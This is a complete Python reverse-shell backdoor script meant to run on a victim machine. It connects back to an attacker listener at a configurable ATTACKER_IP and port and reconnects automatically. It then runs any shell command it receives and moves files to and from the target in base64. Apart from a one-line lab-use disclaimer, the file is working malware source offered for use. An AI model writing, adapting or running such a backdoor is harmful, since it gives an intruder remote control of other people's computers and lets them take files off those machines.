#!/usr/bin/env python3
"""
Reverse Backdoor — Target Side
================================
Runs on the TARGET machine. Connects back to the attacker's listener,
then waits for and executes shell commands remotely.

Supports:
  - Remote command execution (Windows + Linux)
  - File upload from attacker to target
  - File download from target to attacker
  - Persistent connection with auto-reconnect

Usage (on target machine):
    python backdoor.py

    Edit ATTACKER_IP and PORT below before running.

Requirements:
    Python 3 (standard library only — no pip install needed)

⚠️  FOR EDUCATIONAL USE IN LAB ENVIRONMENTS ONLY
"""

import socket
import subprocess
import os
import json
import base64
import time


# ── Configuration ──────────────────────────────────────
ATTACKER_IP = "192.168.1.100"   # Change to your Kali/attacker IP
PORT        = 4444
# ───────────────────────────────────────────────────────


def reliable_send(connection, data):
    """Serialize and send data reliably over socket."""
    json_data = json.dumps(data)
    connection.send(json_data.encode())


def reliable_receive(connection):
    """Receive and deserialize data from socket."""
    json_data = b""
    while True:
        try:
            json_data += connection.recv(1024)
            return json.loads(json_data)
        except ValueError:
            continue


def execute_system_command(command):
    """Run a shell command and return combined stdout + stderr."""
    return subprocess.check_output(
        command,
        shell=True,
        stderr=subprocess.STDOUT,
        stdin=subprocess.DEVNULL
    )


def change_directory(path):
    """Change current working directory."""
    os.chdir(path)
    return f"[+] Changed directory to: {os.getcwd()}"


def read_file(path):
    """Read a file and return base64-encoded content."""
    with open(path, "rb") as f:
        return base64.b64encode(f.read()).decode()


def write_file(path, content):
    """Write base64-decoded content to a file."""
    with open(path, "wb") as f:
        f.write(base64.b64decode(content))
    return f"[+] File written to: {path}"


def connect():
    """Connect back to attacker and wait for commands."""
    while True:
        try:
            connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            connection.connect((ATTACKER_IP, PORT))
            print(f"[+] Connected to {ATTACKER_IP}:{PORT}")
            break
        except Exception:
            # Retry every 20 seconds if connection fails
            time.sleep(20)

    while True:
        try:
            # Wait for command from attacker
            command = reliable_receive(connection)

            # ── Command handling ──────────────────────────
            if command[0] == "exit":
                connection.close()
                break

            elif command[0] == "cd" and len(command) > 1:
                result = change_directory(command[1])

            elif command[0] == "upload":
                # attacker sends: ["upload", "filename", "base64_content"]
                result = write_file(command[1], command[2])

            elif command[0] == "download":
                # attacker sends: ["download", "filepath"]
                result = read_file(command[1])

            else:
                # Regular shell command
                result = execute_system_command(" ".join(command))

            # Send result back to attacker
            reliable_send(connection, result)

        except Exception as e:
            reliable_send(connection, f"[!] Error: {str(e)}")


if __name__ == "__main__":
    connect()
